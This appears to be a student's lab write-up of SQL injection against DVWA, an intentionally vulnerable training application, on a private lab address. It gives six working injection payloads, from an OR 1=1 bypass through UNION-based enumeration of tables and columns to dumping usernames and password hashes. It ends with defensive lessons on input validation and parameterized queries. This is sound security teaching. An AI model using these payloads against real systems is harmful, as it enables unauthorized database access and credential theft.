# SQL Injection Lab – DVWA (Ethical Hacking Practice)

This repository documents a hands-on **SQL Injection** lab carried out in a controlled environment as part of weekly ethical hacking training.

The goal of this lab is to understand how SQL Injection works, why it is dangerous, and how attackers exploit poorly protected input fields.

---

## Ethical Disclaimer

This lab was performed by **Saidat Motunrayo Lawal**:
- In a private lab environment
- On an intentionally vulnerable application (DVWA)
- Strictly for educational and ethical hacking purposes

No production or unauthorized systems were tested.

---

## Objective

To exploit a vulnerable input field using SQL Injection techniques in order to:
- Bypass authentication logic
- Extract database information
- Understand why proper input validation is critical

---

## Tools Used

- Web Browser
- Damn Vulnerable Web Application (DVWA)

---

## Lab Environment

- **Target Application:** DVWA
- **Target URL:** http://172.17.0.2/dvwa
- **Vulnerability Tested:** SQL Injection
- **Security Level:** Low


---

## Step-by-Step Procedure

### 1. Access the Target Application
- Open a web browser
- Navigate to: http://172.17.0.2/dvwa

- - Log in with valid DVWA credentials
 
<img width="1255" height="474" alt="SQL DVWA SITE" src="https://github.com/user-attachments/assets/0e6e0b77-b0a8-4147-b943-ef6d597a4cc8" />

<img width="885" height="681" alt="SQL DVWA page" src="https://github.com/user-attachments/assets/398966e9-1cea-4dcb-a680-e67c2c814a83" />




---

### 2. Set DVWA Security Level
- Click on **DVWA Security**
- Change security level to **Low**
- Click **Submit**

<img width="885" height="681" alt="SQL security level" src="https://github.com/user-attachments/assets/d6dc0816-e3a8-4028-805e-e01022fa58ae" />


*This disables most protections and allows SQL Injection to work easily.*

---

### 3. Navigate to SQL Injection Page
- Click on **SQL Injection** from the DVWA menu

You will see an input field labeled **User ID**.

<img width="885" height="681" alt="SQL ijection" src="https://github.com/user-attachments/assets/59b074f6-2cd2-48f6-9b36-0cd68d74a78d" />


---

## SQL Injection Payloads Used

Each payload builds on the previous one to extract more information from the database.

---

### Payload 1: Authentication Bypass

```sql
' OR 1=1 #
```

<img width="885" height="681" alt="SQL ID 1" src="https://github.com/user-attachments/assets/4031c3a7-8194-42c7-81fe-26d4d60ff73d" />

Observation:
This payload always evaluates as true, allowing access without a valid ID.
-

### Payload 2: Database Version Enumeration
```sql
1' OR 1=1 UNION SELECT 1, VERSION() #
```

<img width="885" height="681" alt="SQL ID 2" src="https://github.com/user-attachments/assets/7e70fc12-65ea-49ea-97aa-dfca09435317" />

Observation:
The database version was successfully displayed, confirming injection capability.
-


### Payload 3: Database Name Enumeration
```sql
1' OR 1=1 UNION SELECT 1, DATABASE() #
```

<img width="885" height="681" alt="SQL ID 3" src="https://github.com/user-attachments/assets/d0ebf3a4-3efa-436b-9902-b5f537b72897" />



Observation:
The name of the active database was revealed.
-

### Payload 4: Table Enumeration
```sql
1' OR 1=1 UNION SELECT 1, table_name FROM information_schema.tables WHERE table_type='base table' AND table_schema='dvwa' #
```
<img width="1214" height="681" alt="SQL ID 4" src="https://github.com/user-attachments/assets/97f4dca6-734d-4bb2-aa6a-f4197a128390" />



Observation:
All tables within the DVWA database were listed.
-

### Payload 5: Column Enumeration
```sql
1' OR 1=1 UNION SELECT 1, column_name FROM information_schema.columns WHERE table_name='users' AND table_schema='dvwa' #
```

<img width="1214" height="681" alt="SQL ID 4" src="https://github.com/user-attachments/assets/0d302dc3-3fe8-4ff4-8b0b-9149dfcc3da8" />


Observation:
Column names from the users table were successfully retrieved.
-

### Payload 6: Extracting User Credentials
```sql
1' OR 1=1 UNION SELECT user, password FROM users #
```
<img width="980" height="681" alt="SQL ID 6" src="https://github.com/user-attachments/assets/afdd5fcc-8551-470a-8092-641c090cae53" />

Observation:
Usernames and password hashes were displayed on the page.
-

## Findings and Observations
- The application trusts user input without validation
- SQL queries can be manipulated to reveal sensitive data
- Attackers can move from simple input bypass to full database compromise

## Why This Vulnerability Matters
SQL Injection can lead to:
- Data breaches
- Credential theft
- Loss of data integrity
- Regulatory non-compliance (PCI DSS, ISO 27001)
- Complete system compromise in poorly segmented environments

*Despite being well-known, SQL Injection remains one of the most common web vulnerabilities.*

## Lessons Learned
- User input should never be trusted
- Parameterized queries and input validation are essential
- Small vulnerabilities can lead to major breaches

